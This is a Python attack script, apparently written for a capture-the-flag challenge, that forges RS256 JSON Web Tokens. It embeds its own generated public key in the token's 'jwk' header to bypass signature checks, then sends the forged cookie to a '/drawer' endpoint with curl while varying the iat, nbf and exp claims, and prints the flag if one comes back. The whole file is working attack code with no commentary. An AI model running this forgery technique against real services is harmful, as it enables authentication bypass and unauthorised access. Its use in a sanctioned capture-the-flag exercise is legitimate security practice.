#!/usr/bin/env python3
"""Test if iat/nbf/exp affect /drawer access."""
import base64, json, subprocess, sys
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes
import time

def b64url(d):
    if isinstance(d, dict): d = json.dumps(d, separators=(',',':')).encode()
    return base64.urlsafe_b64encode(d).rstrip(b'=').decode()

priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
pn = priv.public_key().public_numbers()
n_b64 = base64.urlsafe_b64encode(pn.n.to_bytes((pn.n.bit_length()+7)//8, 'big')).rstrip(b'=').decode()
e_b64 = base64.urlsafe_b64encode(pn.e.to_bytes(3, 'big')).rstrip(b'=').decode()
jwk = {'kty':'RSA','kid':'front-desk-2026','use':'sig','alg':'RS256','n':n_b64,'e':e_b64}

URL = sys.argv[1] if len(sys.argv) > 1 else 'https://paper-trail-d6fc0e93998cc49e.tjc.tf'

def make(payload):
    h = {'alg':'RS256','typ':'JWT','kid':'front-desk-2026','jwk':jwk}
    h_b64 = b64url(h); p_b64 = b64url(payload)
    sig = priv.sign(f'{h_b64}.{p_b64}'.encode(), padding.PKCS1v15(), hashes.SHA256())
    return f'{h_b64}.{p_b64}.{base64.urlsafe_b64encode(sig).rstrip(b"=").decode()}'

def test(payload, label):
    token = make(payload)
    r = subprocess.run(['curl','-sL','-m','8','-w','\n%{http_code}', f'{URL}/drawer','-A','Mozilla/5.0','-b',f'paper_badge={token}'],
                       capture_output=True, text=True, timeout=12)
    parts = r.stdout.rsplit('\n', 1)
    body, code = parts[0], parts[1] if len(parts) > 1 else 'X'
    if 'tjctf{' in body: print(f'[{label}] *** FLAG *** {body[:1500]}'); return True
    msg = 'REJ' if 'rejected' in body else 'ROLE' if 'stays shut' in body else 'NOBADGE' if 'badge is required' in body else 'NEW'
    print(f'[{label}] {code} {msg}')
    return False

base = {"iss":"paper-trail-office","aud":"paper-trail-visitors","sub":"X","name":"X","role":"visitor"}
now = int(time.time())

# Test 1: very old iat
print('== iat / nbf / exp variations ==')
for case in [
    ('iat=0', {'iat':0,'nbf':0,'exp':now+3600}),
    ('iat=neg', {'iat':-1000,'nbf':-1000,'exp':now+3600}),
    ('iat=very-old', {'iat':1,'nbf':1,'exp':9999999999}),
    ('iat=tomorrow', {'iat':now+86400,'nbf':now+86400,'exp':now+90000}),
    ('exp=way-future', {'iat':now,'nbf':now,'exp':9999999999}),
    ('no-iat', {'exp':now+3600}),
    ('no-nbf', {'iat':now,'exp':now+3600}),
    ('no-exp', {'iat':now,'nbf':now}),
    ('iat>nbf>exp-mismatch', {'iat':now+1000,'nbf':now-1000,'exp':now+3600}),
]:
    p = dict(base)
    p.update(case[1])
    if test(p, case[0]):
        sys.exit(0)
